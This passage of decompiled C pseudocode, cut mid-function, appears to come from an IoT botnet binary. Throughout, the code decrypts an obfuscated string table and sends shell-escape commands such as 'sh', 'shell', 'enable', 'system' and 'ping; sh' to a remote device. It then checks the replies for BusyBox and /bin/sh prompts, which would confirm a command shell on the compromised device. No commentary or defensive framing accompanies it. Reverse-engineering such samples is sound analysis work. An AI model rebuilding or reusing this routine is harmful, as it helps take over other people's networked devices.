                        cVar4 = *(char *)((int)&local_278 + iVar33);
                        *(undefined1 *)((int)&local_278 + iVar32) =
                             *(undefined1 *)((int)&local_278 + (uint)bVar50);
                        cVar74 = cVar4 + cVar74;
                        *(char *)((int)&local_278 + (uint)bVar50) = cVar3;
                        uVar98 = (uVar97 >> 0x1f | uVar97 << 1) ^ 0xd800a4;
                        if (-1 < (int)uVar97) {
                          uVar98 = uVar97 >> 0x1f | uVar97 << 1;
                        }
                        uVar102 = uVar102 - 1;
                        uVar75 = *(byte *)((int)&local_278 +
                                          ((uint)*(byte *)((int)&local_278 +
                                                          (uint)(byte)(cVar74 + bVar50)) +
                                           (uint)*(byte *)((int)&local_278 + iVar33) & 0xff)) ^
                                 uVar98;
                        uVar97 = uVar75 & 0xff;
                        puVar94 = (uint *)((uint)*pbVar100 ^ uVar97 >> 4 ^
                                          (uVar75 << 3 | uVar97 >> 5));
                        *pbVar100 = (byte)puVar94;
                        puVar28 = (uint *)0xd800a4;
                        pbVar100 = pbVar100 + 1;
                        uVar97 = uVar98;
                      } while (uVar102 != 0);
                    }
                    *(char *)((int)puVar91 + 0x176) = '\x01';
                    iVar32 = piVar45[1];
                  }
                  else {
                    iVar32 = piVar45[1];
                  }
                  if (0 < iVar32) {
                    puVar91 = (uint *)*puVar90;
                    iVar33 = 0;
                    iVar34 = *piVar45;
                    while( true ) {
                      iVar35 = *(int *)(iVar34 + iVar33 * 4);
                      puVar46 = (uint *)FUN_0006a0a8(iVar35);
                      if (puVar46 <= puVar91) break;
LAB_000553cc:
                      iVar33 = iVar33 + 1;
                      if (iVar33 == iVar32) {
                        if (0 < iVar32) {
                          puVar28 = (uint *)0x0;
                          do {
                            if (*(int *)(*piVar45 + (int)puVar28 * 4) != 0) {
                              thunk_FUN_000623e0();
                              iVar32 = piVar45[1];
                              *(undefined4 *)(*piVar45 + (int)puVar28 * 4) = 0;
                            }
                            puVar28 = (uint *)((int)puVar28 + 1);
                          } while ((int)puVar28 < iVar32);
                        }
                        goto LAB_00055488;
                      }
                    }
                    uVar102 = 0;
                    pcVar71 = pcVar70;
                    while( true ) {
                      puVar28 = (uint *)0x0;
                      if (puVar46 != (uint *)0x0) {
                        while( true ) {
                          puVar86 = (uint *)(uint)*(byte *)(iVar35 + (int)puVar28);
                          if (puVar86 != (uint *)0x3f) {
                            puVar94 = (uint *)(uint)(byte)pcVar71[(int)puVar28];
                          }
                          if (puVar86 != (uint *)0x3f && puVar94 != puVar86) break;
                          puVar28 = (uint *)((int)puVar28 + 1);
                          if (puVar46 == puVar28) goto LAB_000553c0;
                        }
                      }
                      if (puVar28 == puVar46) break;
                      uVar102 = uVar102 + 1;
                      pcVar71 = pcVar71 + 1;
                      if ((uint)((int)puVar91 - (int)puVar46) < uVar102) goto LAB_000553cc;
                    }
LAB_000553c0:
                    if ((char *)(uVar102 + (int)puVar46) == (char *)0xffffffff) goto LAB_000553cc;
                    iVar33 = 0;
                    do {
                      if (*(int *)(*piVar45 + iVar33 * 4) != 0) {
                        thunk_FUN_000623e0();
                        iVar32 = piVar45[1];
                        *(undefined4 *)(*piVar45 + iVar33 * 4) = 0;
                      }
                      iVar33 = iVar33 + 1;
                    } while (iVar33 < iVar32);
                    goto LAB_0005556c;
                  }
LAB_00055488:
                  if (*piVar45 != 0) {
                    thunk_FUN_000623e0();
                  }
                  thunk_FUN_000623e0(piVar45);
                  uVar98 = *puVar90;
                  uVar97 = uVar98;
                  uVar102 = extraout_r3;
                  while (uVar75 = uVar97, 1 < (int)uVar75) {
                    uVar78 = (byte)pcVar69[uVar75] - 0x23;
                    uVar97 = uVar102;
                    if ((uVar78 < 0x1c) &&
                       (uVar97 = uVar75, (1 << (uVar78 & 0xff) & 0x8800007U) == 0)) {
                      uVar97 = uVar102;
                    }
                    uVar102 = uVar97;
                    uVar97 = uVar75 - 1;
                    if ((uVar78 < 0x1c) &&
                       (uVar97 = uVar75 - 1, (1 << (uVar78 & 0xff) & 0x8800007U) != 0)) {
LAB_00055a80:
                      if (0 < (int)uVar102) {
                        FUN_00064a14(*puVar52,"sh\r\nshell\r\nenable\r\nsystem\r\nping; sh\r\n\r\n",
                                     0x27);
                        puVar28 = DAT_0009224c;
                        if (*(char *)((int)DAT_0009224c + 0x17e) != '\0') {
                          FUN_0003b4d0(&local_1278);
                          pbVar100 = (byte *)puVar28[0x5e];
                          uVar102 = (uint)(ushort)puVar28[0x5f];
                          FUN_00037950(&local_278,&local_1278,0x100);
                          if (uVar102 != 0) {
                            iVar32 = 0;
                            uVar98 = 0;
                            iVar33 = 0;
                            uVar97 = 1;
                            do {
                              uVar75 = (uVar97 >> 0x1f | uVar97 << 1) ^ 0xd800a4;
                              iVar32 = (iVar32 + 1) % 0x100;
                              bVar50 = *(byte *)((int)&local_278 + iVar32);
                              uVar98 = bVar50 + uVar98;
                              sVar1 = (short)iVar32 + ((ushort)uVar98 & 0xff);
                              iVar34 = (int)(short)(sVar1 - (sVar1 + ((ushort)(sVar1 >> 0xf) >> 7 &
                                                                     0xff) & 0xff00));
                              bVar2 = *(byte *)((int)&local_278 + iVar34);
                              *(undefined1 *)((int)&local_278 + iVar32) =
                                   *(undefined1 *)((int)&local_278 + (uVar98 & 0xff));
                              iVar33 = (uint)bVar2 + iVar33;
                              *(byte *)((int)&local_278 + (uVar98 & 0xff)) = bVar50;
                              if (-1 < (int)uVar97) {
                                uVar75 = uVar97 >> 0x1f | uVar97 << 1;
                              }
                              uVar102 = uVar102 - 1;
                              uVar78 = *(byte *)((int)&local_278 +
                                                ((uint)*(byte *)((int)&local_278 +
                                                                (iVar33 + uVar98 & 0xff)) +
                                                 (uint)*(byte *)((int)&local_278 + iVar34) & 0xff))
                                       ^ uVar75;
                              uVar97 = uVar78 & 0xff;
                              *pbVar100 = *pbVar100 ^ (byte)(uVar97 >> 4) ^
                                          ((byte)(uVar78 << 3) | (byte)(uVar97 >> 5));
                              pbVar100 = pbVar100 + 1;
                              uVar97 = uVar75;
                            } while (uVar102 != 0);
                          }
                          *(char *)((int)puVar28 + 0x17e) = '\0';
                        }
                        uVar102 = puVar28[0x5e];
                        uVar97 = *puVar52;
                        uVar72 = FUN_0006a0a8(uVar102);
                        FUN_00064a14(uVar97,uVar102,uVar72);
                        FUN_00064a14(*puVar52,"\r\n",2);
                        puVar94 = DAT_0009224c;
                        puVar28 = DAT_0009224c;
                        if (*(char *)((int)DAT_0009224c + 0x17e) == '\0') {
                          FUN_0003b4d0(&local_1278);
                          pbVar100 = (byte *)puVar94[0x5e];
                          uVar102 = (uint)(ushort)puVar94[0x5f];
                          FUN_00037950(&local_278,&local_1278,0x100);
                          if (uVar102 != 0) {
                            iVar32 = 0;
                            bVar50 = 0;
                            cVar74 = '\0';
                            uVar97 = 1;
                            do {
                              uVar98 = (uVar97 >> 0x1f | uVar97 << 1) ^ 0xd800a4;
                              iVar32 = (iVar32 + 1) % 0x100;
                              cVar3 = *(char *)((int)&local_278 + iVar32);
                              bVar50 = cVar3 + bVar50;
                              sVar1 = (short)iVar32 + (ushort)bVar50;
                              iVar33 = (int)(short)(sVar1 - (sVar1 + ((ushort)(sVar1 >> 0xf) >> 7 &
                                                                     0xff) & 0xff00));
                              cVar4 = *(char *)((int)&local_278 + iVar33);
                              *(undefined1 *)((int)&local_278 + iVar32) =
                                   *(undefined1 *)((int)&local_278 + (uint)bVar50);
                              cVar74 = cVar4 + cVar74;
                              *(char *)((int)&local_278 + (uint)bVar50) = cVar3;
                              if (-1 < (int)uVar97) {
                                uVar98 = uVar97 >> 0x1f | uVar97 << 1;
                              }
                              uVar102 = uVar102 - 1;
                              uVar75 = *(byte *)((int)&local_278 +
                                                ((uint)*(byte *)((int)&local_278 +
                                                                (uint)(byte)(cVar74 + bVar50)) +
                                                 (uint)*(byte *)((int)&local_278 + iVar33) & 0xff))
                                       ^ uVar98;
                              uVar97 = uVar75 & 0xff;
                              *pbVar100 = *pbVar100 ^ (byte)(uVar97 >> 4) ^
                                          ((byte)(uVar75 << 3) | (byte)(uVar97 >> 5));
                              pbVar100 = pbVar100 + 1;
                              uVar97 = uVar98;
                            } while (uVar102 != 0);
                          }
                          puVar28 = (uint *)0x1;
                          *(char *)((int)puVar94 + 0x17e) = '\x01';
                        }
                        *puVar76 = 6;
                      }
                      goto LAB_00055804;
                    }
                  }
                  if (6 < uVar98) {
                    uVar97 = 0;
                    while( true ) {
                      cVar74 = pcVar93[uVar97 + 0x1c];
                      bVar104 = cVar74 == 'B';
                      if (bVar104) {
                        cVar74 = pcVar93[uVar97 + 0x1d];
                      }
                      if (bVar104 && cVar74 == 'u') break;
LAB_00055840:
                      uVar97 = uVar97 + 1;
                      if (uVar98 - 7 < uVar97) {
LAB_000558a4:
                        if (0xd < uVar98) {
                          uVar97 = 0;
                          do {
                            if (pcVar93[uVar97 + 0x1c] == 'b') {
                              cVar74 = pcVar93[uVar97 + 0x1d];
                              bVar104 = cVar74 == 'u';
                              if (bVar104) {
                                cVar74 = pcVar93[uVar97 + 0x1e];
                              }
                              if (bVar104 && cVar74 == 'i') {
                                cVar74 = pcVar93[uVar97 + 0x1f];
                                bVar104 = cVar74 == 'l';
                                if (bVar104) {
                                  cVar74 = pcVar93[uVar97 + 0x20];
                                }
                                if (bVar104 && cVar74 == 't') {
                                  cVar74 = pcVar93[uVar97 + 0x21];
                                  bVar104 = cVar74 == '-';
                                  if (bVar104) {
                                    cVar74 = pcVar93[uVar97 + 0x22];
                                  }
                                  if (bVar104 && cVar74 == 'i') {
                                    cVar74 = pcVar93[uVar97 + 0x23];
                                    bVar104 = cVar74 == 'n';
                                    if (bVar104) {
                                      cVar74 = pcVar93[uVar97 + 0x24];
                                    }
                                    if (bVar104 && cVar74 == ' ') {
                                      cVar74 = pcVar93[uVar97 + 0x25];
                                      bVar104 = cVar74 == 's';
                                      if (bVar104) {
                                        cVar74 = pcVar93[uVar97 + 0x26];
                                      }
                                      if (bVar104 && cVar74 == 'h') {
                                        cVar74 = pcVar93[uVar97 + 0x27];
                                        bVar104 = cVar74 == 'e';
                                        if (bVar104) {
                                          cVar74 = pcVar93[uVar97 + 0x28];
                                        }
                                        if ((bVar104 && cVar74 == 'l') &&
                                           (pcVar93[uVar97 + 0x29] == 'l')) {
                                          uVar102 = uVar97 + 0xe;
                                          if (uVar97 != 0xfffffff1) goto LAB_00055a80;
                                          break;
                                        }
                                      }
                                    }
                                  }
                                }
                              }
                            }
                            uVar97 = uVar97 + 1;
                          } while (uVar97 <= uVar98 - 0xe);
                        }
                        if (7 < uVar98) {
                          uVar97 = 0;
                          do {
                            if (pcVar93[uVar97 + 0x1c] == 'b') {
                              cVar74 = pcVar93[uVar97 + 0x1d];
                              bVar104 = cVar74 == 'u';
                              if (bVar104) {
                                cVar74 = pcVar93[uVar97 + 0x1e];
                              }
                              if (bVar104 && cVar74 == 'i') {
                                cVar74 = pcVar93[uVar97 + 0x1f];
                                bVar104 = cVar74 == 'l';
                                if (bVar104) {
                                  cVar74 = pcVar93[uVar97 + 0x20];
                                }
                                if (bVar104 && cVar74 == 't') {
                                  cVar74 = pcVar93[uVar97 + 0x21];
                                  bVar104 = cVar74 == '-';
                                  if (bVar104) {
                                    cVar74 = pcVar93[uVar97 + 0x22];
                                  }
                                  if ((bVar104 && cVar74 == 'i') && (pcVar93[uVar97 + 0x23] == 'n'))
                                  {
                                    uVar102 = uVar97 + 8;
                                    if (uVar97 != 0xfffffff7) goto LAB_00055a80;
                                    break;
                                  }
                                }
                              }
                            }
                            uVar97 = uVar97 + 1;
                          } while (uVar97 <= uVar98 - 8);
                        }
                        if (6 < uVar98) {
                          uVar97 = 0;
                          do {
                            cVar74 = pcVar93[uVar97 + 0x1c];
                            bVar104 = cVar74 == '/';
                            if (bVar104) {
                              cVar74 = pcVar93[uVar97 + 0x1d];
                            }
                            if (bVar104 && cVar74 == 'b') {
                              cVar74 = pcVar93[uVar97 + 0x1e];
                              bVar104 = cVar74 == 'i';
                              if (bVar104) {
                                cVar74 = pcVar93[uVar97 + 0x1f];
                              }
                              if (bVar104 && cVar74 == 'n') {
                                cVar74 = pcVar93[uVar97 + 0x20];
                                bVar104 = cVar74 == '/';
                                if (bVar104) {
                                  cVar74 = pcVar93[uVar97 + 0x21];
                                }
                                if ((bVar104 && cVar74 == 's') && (pcVar93[uVar97 + 0x22] == 'h')) {
                                  uVar102 = uVar97 + 7;
                                  if (uVar97 != 0xfffffff8) goto LAB_00055a80;
                                  break;
                                }
                              }
                            }
                            uVar97 = uVar97 + 1;
                          } while (uVar97 <= uVar98 - 7);
                        }
                        goto LAB_00055804;
                      }
                    }
                    cVar74 = pcVar93[uVar97 + 0x1e];
                    bVar104 = cVar74 == 's';
                    if (bVar104) {
                      cVar74 = pcVar93[uVar97 + 0x1f];
                    }
                    if (!bVar104 || cVar74 != 'y') goto LAB_00055840;
                    cVar74 = pcVar93[uVar97 + 0x20];
                    bVar104 = cVar74 == 'B';
                    if (bVar104) {
                      cVar74 = pcVar93[uVar97 + 0x21];
                    }
                    if ((!bVar104 || cVar74 != 'o') || (pcVar93[uVar97 + 0x22] != 'x'))
                    goto LAB_00055840;
                    uVar102 = uVar97 + 7;
                    if (uVar97 != 0xfffffff8) goto LAB_00055a80;
                    goto LAB_000558a4;
                  }
                  goto LAB_00055804;
                case 5:
                  puVar91 = puVar76;
                  if (*(char *)((int)DAT_0009224c + 0x176) != '\0') {
                    FUN_0003b4d0(&local_1278);
                    pbVar100 = (byte *)puVar94[0x5c];
                    uVar102 = (uint)(ushort)puVar94[0x5d];
                    FUN_00037950(&local_278,&local_1278,0x100);
                    if (uVar102 != 0) {
                      iVar32 = 0;
                      bVar50 = 0;
                      cVar74 = '\0';
                      uVar97 = 1;
                      do {
                        uVar98 = (uVar97 >> 0x1f | uVar97 << 1) ^ 0xd800a4;
                        iVar32 = (iVar32 + 1) % 0x100;
                        cVar3 = *(char *)((int)&local_278 + iVar32);
                        bVar50 = cVar3 + bVar50;
                        sVar1 = (short)iVar32 + (ushort)bVar50;
                        iVar33 = (int)(short)(sVar1 - (sVar1 + ((ushort)(sVar1 >> 0xf) >> 7 & 0xff)
                                                      & 0xff00));
                        cVar4 = *(char *)((int)&local_278 + iVar33);
                        *(undefined1 *)((int)&local_278 + iVar32) =
                             *(undefined1 *)((int)&local_278 + (uint)bVar50);
                        cVar74 = cVar4 + cVar74;
                        *(char *)((int)&local_278 + (uint)bVar50) = cVar3;
                        if (-1 < (int)uVar97) {
                          uVar98 = uVar97 >> 0x1f | uVar97 << 1;
                        }
                        uVar102 = uVar102 - 1;
                        uVar75 = *(byte *)((int)&local_278 +
                                          ((uint)*(byte *)((int)&local_278 +
                                                          (uint)(byte)(cVar74 + bVar50)) +
                                           (uint)*(byte *)((int)&local_278 + iVar33) & 0xff)) ^
                                 uVar98;
                        uVar97 = uVar75 & 0xff;
                        puVar91 = (uint *)((uint)*pbVar100 ^ uVar97 >> 4 ^
                                          (uVar75 << 3 | uVar97 >> 5));
                        *pbVar100 = (byte)puVar91;
                        pbVar100 = pbVar100 + 1;
                        uVar97 = uVar98;
                      } while (uVar102 != 0);
                    }
                    *(char *)((int)puVar94 + 0x176) = '\0';
                  }
                  puVar28 = (uint *)&DAT_00092248;
                  piVar45 = (int *)FUN_00058624(puVar94[0x5c],&DAT_0001527e);
                  puVar94 = DAT_0009224c;
                  if (*(char *)((int)DAT_0009224c + 0x176) == '\0') {
                    FUN_0003b4d0(&local_1278);
                    pbVar100 = (byte *)puVar94[0x5c];
                    uVar102 = (uint)(ushort)puVar94[0x5d];
                    FUN_00037950(&local_278,&local_1278,0x100);
                    puVar28 = (uint *)&local_1278;
                    if (uVar102 != 0) {
                      iVar32 = 0;
                      bVar50 = 0;
                      cVar74 = '\0';
                      uVar97 = 1;
                      do {
                        iVar32 = (iVar32 + 1) % 0x100;
                        cVar3 = *(char *)((int)&local_278 + iVar32);
                        bVar50 = cVar3 + bVar50;
                        sVar1 = (short)iVar32 + (ushort)bVar50;
                        iVar33 = (int)(short)(sVar1 - (sVar1 + ((ushort)(sVar1 >> 0xf) >> 7 & 0xff)
                                                      & 0xff00));
                        cVar4 = *(char *)((int)&local_278 + iVar33);
                        *(undefined1 *)((int)&local_278 + iVar32) =
                             *(undefined1 *)((int)&local_278 + (uint)bVar50);
                        cVar74 = cVar4 + cVar74;
                        *(char *)((int)&local_278 + (uint)bVar50) = cVar3;
                        uVar98 = (uVar97 >> 0x1f | uVar97 << 1) ^ 0xd800a4;
                        if (-1 < (int)uVar97) {
                          uVar98 = uVar97 >> 0x1f | uVar97 << 1;
                        }
                        uVar102 = uVar102 - 1;
                        uVar75 = *(byte *)((int)&local_278 +
                                          ((uint)*(byte *)((int)&local_278 +
                                                          (uint)(byte)(cVar74 + bVar50)) +
                                           (uint)*(byte *)((int)&local_278 + iVar33) & 0xff)) ^
                                 uVar98;
                        uVar97 = uVar75 & 0xff;
                        puVar91 = (uint *)((uint)*pbVar100 ^ uVar97 >> 4 ^
                                          (uVar75 << 3 | uVar97 >> 5));
                        *pbVar100 = (byte)puVar91;
                        puVar28 = (uint *)0xd800a4;
                        pbVar100 = pbVar100 + 1;
                        uVar97 = uVar98;
                      } while (uVar102 != 0);
                    }
                    *(char *)((int)puVar94 + 0x176) = '\x01';
                    iVar32 = piVar45[1];
                  }
                  else {
                    iVar32 = piVar45[1];
                  }
                  if (0 < iVar32) {
                    puVar94 = (uint *)*puVar90;
                    iVar33 = 0;
                    iVar34 = *piVar45;
                    do {
                      iVar35 = *(int *)(iVar34 + iVar33 * 4);
                      puVar46 = (uint *)FUN_0006a0a8(iVar35);
                      if (puVar46 <= puVar94) {
                        uVar102 = 0;
                        pcVar71 = pcVar70;
                        do {
                          puVar28 = (uint *)0x0;
                          if (puVar46 != (uint *)0x0) {
                            while( true ) {
                              puVar86 = (uint *)(uint)*(byte *)(iVar35 + (int)puVar28);
                              if (puVar86 != (uint *)0x3f) {
                                puVar91 = (uint *)(uint)(byte)pcVar71[(int)puVar28];
                              }
                              if (puVar86 != (uint *)0x3f && puVar91 != puVar86) break;
                              puVar28 = (uint *)((int)puVar28 + 1);
                              if (puVar46 == puVar28) goto LAB_00053000;
                            }
                          }
                          if (puVar28 == puVar46) {
LAB_00053000:
                            if ((char *)(uVar102 + (int)puVar46) != (char *)0xffffffff)
                            goto LAB_000550dc;
                            break;
                          }
                          uVar102 = uVar102 + 1;
                          pcVar71 = pcVar71 + 1;
                        } while (uVar102 <= (uint)((int)puVar94 - (int)puVar46));
                      }
                      iVar33 = iVar33 + 1;
                    } while (iVar33 != iVar32);
                    if (0 < iVar32) {
                      puVar28 = (uint *)0x0;
                      do {
                        if (*(int *)(*piVar45 + (int)puVar28 * 4) != 0) {
                          thunk_FUN_000623e0();
                          iVar32 = piVar45[1];
                          *(undefined4 *)(*piVar45 + (int)puVar28 * 4) = 0;
                        }
                        puVar28 = (uint *)((int)puVar28 + 1);
                      } while ((int)puVar28 < iVar32);
                    }
                  }
                  if (*piVar45 != 0) {
                    thunk_FUN_000623e0();
                  }
                  thunk_FUN_000623e0(piVar45);
                  puVar91 = (uint *)*puVar90;
                  puVar94 = puVar91;
                  local_19bc = extraout_r2;
                  do {
                    puVar46 = puVar94;
                    if ((int)puVar46 < 2) {
                      if (puVar91 < (uint *)0x7) goto LAB_00055804;
                      pcVar71 = (char *)0x0;
                      goto LAB_00053d68;
                    }
                    uVar102 = (byte)pcVar69[(int)puVar46] - 0x23;
                    puVar94 = local_19bc;
                    if ((uVar102 < 0x1c) &&
                       (puVar94 = puVar46, (1 << (uVar102 & 0xff) & 0x8800007U) == 0)) {
                      puVar94 = local_19bc;
                    }
                    local_19bc = puVar94;
                    puVar94 = (uint *)((int)puVar46 + -1);
                  } while ((0x1b < uVar102) ||
                          (puVar94 = (uint *)((int)puVar46 + -1),
                          (1 << (uVar102 & 0xff) & 0x8800007U) == 0));
                  goto LAB_00053e44;
                case 6:
                  puVar28 = puVar76;
                  if (*(char *)((int)DAT_0009224c + 0x176) != '\0') {
                    FUN_0003b4d0(&local_1278);
                    pbVar100 = (byte *)puVar94[0x5c];
                    uVar102 = (uint)(ushort)puVar94[0x5d];
                    FUN_00037950(&local_278,&local_1278,0x100);
                    if (uVar102 != 0) {
                      iVar32 = 0;
                      bVar50 = 0;
                      cVar74 = '\0';
                      uVar97 = 1;
                      do {
                        uVar98 = (uVar97 >> 0x1f | uVar97 << 1) ^ 0xd800a4;
                        iVar32 = (iVar32 + 1) % 0x100;
                        cVar3 = *(char *)((int)&local_278 + iVar32);
                        bVar50 = cVar3 + bVar50;
                        sVar1 = (short)iVar32 + (ushort)bVar50;
                        iVar33 = (int)(short)(sVar1 - (sVar1 + ((ushort)(sVar1 >> 0xf) >> 7 & 0xff)
                                                      & 0xff00));
                        cVar4 = *(char *)((int)&local_278 + iVar33);
                        *(undefined1 *)((int)&local_278 + iVar32) =
                             *(undefined1 *)((int)&local_278 + (uint)bVar50);
                        cVar74 = cVar4 + cVar74;
                        *(char *)((int)&local_278 + (uint)bVar50) = cVar3;
                        if (-1 < (int)uVar97) {
                          uVar98 = uVar97 >> 0x1f | uVar97 << 1;
                        }
                        uVar102 = uVar102 - 1;
                        uVar75 = *(byte *)((int)&local_278 +
                                          ((uint)*(byte *)((int)&local_278 +
                                                          (uint)(byte)(cVar74 + bVar50)) +
                                           (uint)*(byte *)((int)&local_278 + iVar33) & 0xff)) ^
                                 uVar98;
                        uVar97 = uVar75 & 0xff;
                        puVar28 = (uint *)((uint)*pbVar100 ^ uVar97 >> 4 ^
                                          (uVar75 << 3 | uVar97 >> 5));
                        *pbVar100 = (byte)puVar28;
                        pbVar100 = pbVar100 + 1;
                        uVar97 = uVar98;
                      } while (uVar102 != 0);
                    }
                    *(char *)((int)puVar94 + 0x176) = '\0';
                  }
                  piVar45 = (int *)FUN_00058624(puVar94[0x5c],&DAT_0001527e);
                  puVar94 = DAT_0009224c;
                  if (*(char *)((int)DAT_0009224c + 0x176) == '\0') {
                    FUN_0003b4d0(&local_1278);
                    pbVar100 = (byte *)puVar94[0x5c];
                    uVar102 = (uint)(ushort)puVar94[0x5d];
                    FUN_00037950(&local_278,&local_1278,0x100);
                    if (uVar102 != 0) {
                      iVar32 = 0;
                      bVar50 = 0;
                      cVar74 = '\0';
                      uVar97 = 1;
                      do {
                        iVar32 = (iVar32 + 1) % 0x100;
                        cVar3 = *(char *)((int)&local_278 + iVar32);
                        bVar50 = cVar3 + bVar50;
                        sVar1 = (short)iVar32 + (ushort)bVar50;
                        iVar33 = (int)(short)(sVar1 - (sVar1 + ((ushort)(sVar1 >> 0xf) >> 7 & 0xff)
                                                      & 0xff00));
                        cVar4 = *(char *)((int)&local_278 + iVar33);
                        *(undefined1 *)((int)&local_278 + iVar32) =
                             *(undefined1 *)((int)&local_278 + (uint)bVar50);
                        cVar74 = cVar4 + cVar74;
                        *(char *)((int)&local_278 + (uint)bVar50) = cVar3;
                        uVar98 = (uVar97 >> 0x1f | uVar97 << 1) ^ 0xd800a4;
                        if (-1 < (int)uVar97) {
                          uVar98 = uVar97 >> 0x1f | uVar97 << 1;
                        }
                        uVar102 = uVar102 - 1;
                        uVar75 = *(byte *)((int)&local_278 +
                                          ((uint)*(byte *)((int)&local_278 +
                                                          (uint)(byte)(cVar74 + bVar50)) +
                                           (uint)*(byte *)((int)&local_278 + iVar33) & 0xff)) ^
                                 uVar98;
                        uVar97 = uVar75 & 0xff;
                        puVar28 = (uint *)((uint)*pbVar100 ^ uVar97 >> 4 ^
                                          (uVar75 << 3 | uVar97 >> 5));
                        *pbVar100 = (byte)puVar28;
                        pbVar100 = pbVar100 + 1;
                        uVar97 = uVar98;
                      } while (uVar102 != 0);
                    }
                    *(char *)((int)puVar94 + 0x176) = '\x01';
                    iVar32 = piVar45[1];
                  }
                  else {
                    iVar32 = piVar45[1];
                  }
                  if (0 < iVar32) {
                    uVar102 = *puVar90;
                    iVar33 = 0;
                    iVar34 = *piVar45;
                    do {
                      iVar35 = *(int *)(iVar34 + iVar33 * 4);
                      uVar97 = FUN_0006a0a8(iVar35);
                      if (uVar97 <= uVar102) {
                        uVar98 = 0;
                        pcVar71 = pcVar70;
                        do {
                          uVar75 = 0;
                          if (uVar97 != 0) {
                            while( true ) {
                              puVar94 = (uint *)(uint)*(byte *)(iVar35 + uVar75);
                              if (puVar94 != (uint *)0x3f) {
                                puVar28 = (uint *)(uint)(byte)pcVar71[uVar75];
                              }
                              if (puVar94 != (uint *)0x3f && puVar28 != puVar94) break;
                              uVar75 = uVar75 + 1;
                              if (uVar97 == uVar75) goto LAB_00052728;
                            }
                          }
                          if (uVar75 == uVar97) {
LAB_00052728:
                            if (uVar98 + uVar97 != -1) goto LAB_000550dc;
                            break;
                          }
                          uVar98 = uVar98 + 1;
                          pcVar71 = pcVar71 + 1;
                        } while (uVar98 <= uVar102 - uVar97);
                      }
                      iVar33 = iVar33 + 1;
                    } while (iVar33 != iVar32);
                    if (0 < iVar32) {
                      iVar33 = 0;
                      do {
                        if (*(int *)(*piVar45 + iVar33 * 4) != 0) {
                          thunk_FUN_000623e0();
                          iVar32 = piVar45[1];
                          *(undefined4 *)(*piVar45 + iVar33 * 4) = 0;
                        }
                        iVar33 = iVar33 + 1;
                      } while (iVar33 < iVar32);
                    }
                  }
                  if (*piVar45 != 0) {
                    thunk_FUN_000623e0();
                  }
                  thunk_FUN_000623e0(piVar45);
                  puVar94 = DAT_0009224c;
                  if (*(char *)((int)DAT_0009224c + 0x186) != '\0') {
                    FUN_0003b4d0(&local_1278);
                    pbVar100 = (byte *)puVar94[0x60];
                    uVar102 = (uint)(ushort)puVar94[0x61];
                    FUN_00037950(&local_278,&local_1278,0x100);
                    if (uVar102 != 0) {
                      iVar32 = 0;
                      uVar98 = 0;
                      iVar33 = 0;
                      uVar97 = 1;
                      do {
                        uVar75 = (uVar97 >> 0x1f | uVar97 << 1) ^ 0xd800a4;
                        iVar32 = (iVar32 + 1) % 0x100;
                        bVar50 = *(byte *)((int)&local_278 + iVar32);
                        uVar98 = bVar50 + uVar98;
                        sVar1 = (short)iVar32 + ((ushort)uVar98 & 0xff);
                        iVar34 = (int)(short)(sVar1 - (sVar1 + ((ushort)(sVar1 >> 0xf) >> 7 & 0xff)
                                                      & 0xff00));
                        bVar2 = *(byte *)((int)&local_278 + iVar34);
                        *(undefined1 *)((int)&local_278 + iVar32) =
                             *(undefined1 *)((int)&local_278 + (uVar98 & 0xff));
                        iVar33 = (uint)bVar2 + iVar33;
                        *(byte *)((int)&local_278 + (uVar98 & 0xff)) = bVar50;
                        if (-1 < (int)uVar97) {
                          uVar75 = uVar97 >> 0x1f | uVar97 << 1;
                        }
                        uVar102 = uVar102 - 1;
                        uVar78 = *(byte *)((int)&local_278 +
                                          ((uint)*(byte *)((int)&local_278 +
                                                          (iVar33 + uVar98 & 0xff)) +
                                           (uint)*(byte *)((int)&local_278 + iVar34) & 0xff)) ^
                                 uVar75;
                        uVar97 = uVar78 & 0xff;
                        *pbVar100 = *pbVar100 ^ (byte)(uVar97 >> 4) ^
                                    ((byte)(uVar78 << 3) | (byte)(uVar97 >> 5));
                        pbVar100 = pbVar100 + 1;
                        uVar97 = uVar75;
                      } while (uVar102 != 0);
                    }
                    *(char *)((int)puVar94 + 0x186) = '\0';
                  }
                  pbVar100 = (byte *)puVar94[0x60];
                  puVar28 = (uint *)*puVar90;
                  local_19b0 = (uint *)FUN_0006a0a8(pbVar100);
                  if (puVar28 < local_19b0) {
                    local_19b0 = (uint *)0xffffffff;
                  }
                  else {
                    uVar97 = (int)puVar28 - (int)local_19b0;
                    uVar102 = 0;
                    pcVar71 = pcVar70;
                    puVar91 = puVar90;
                    do {
                      puVar28 = (uint *)0x0;
                      if (local_19b0 != (uint *)0x0) {
                        while( true ) {
                          puVar46 = (uint *)(uint)pbVar100[(int)puVar28];
                          if (puVar46 != (uint *)0x3f) {
                            puVar91 = (uint *)(uint)(byte)pcVar71[(int)puVar28];
                          }
                          if (puVar46 != (uint *)0x3f && puVar91 != puVar46) break;
                          puVar28 = (uint *)((int)puVar28 + 1);
                          if (local_19b0 == puVar28) goto LAB_000529bc;
                        }
                      }
                      if (puVar28 == local_19b0) {
LAB_000529bc:
                        local_19b0 = (uint *)(uVar102 + (int)local_19b0);
                        goto LAB_000529c4;
                      }
                      uVar102 = uVar102 + 1;
                      pcVar71 = pcVar71 + 1;
                    } while (uVar102 <= uVar97);
                    local_19b0 = (uint *)0xffffffff;
                  }
LAB_000529c4:
                  FUN_0003b4d0(&local_1278);
                  uVar102 = (uint)(ushort)puVar94[0x61];
                  FUN_00037950(&local_278,&local_1278,0x100);
                  if (uVar102 != 0) {
                    iVar32 = 0;
                    bVar50 = 0;
                    cVar74 = '\0';
                    uVar97 = 1;
                    do {
                      iVar32 = (iVar32 + 1) % 0x100;
                      cVar3 = *(char *)((int)&local_278 + iVar32);
                      bVar50 = cVar3 + bVar50;
                      sVar1 = (short)iVar32 + (ushort)bVar50;
                      iVar33 = (int)(short)(sVar1 - (sVar1 + ((ushort)(sVar1 >> 0xf) >> 7 & 0xff) &
                                                    0xff00));
                      cVar4 = *(char *)((int)&local_278 + iVar33);
                      *(undefined1 *)((int)&local_278 + iVar32) =
                           *(undefined1 *)((int)&local_278 + (uint)bVar50);
                      cVar74 = cVar4 + cVar74;
                      *(char *)((int)&local_278 + (uint)bVar50) = cVar3;
                      uVar98 = (uVar97 >> 0x1f | uVar97 << 1) ^ 0xd800a4;
                      if (-1 < (int)uVar97) {
                        uVar98 = uVar97 >> 0x1f | uVar97 << 1;
                      }
                      uVar102 = uVar102 - 1;
                      uVar75 = *(byte *)((int)&local_278 +
                                        ((uint)*(byte *)((int)&local_278 +
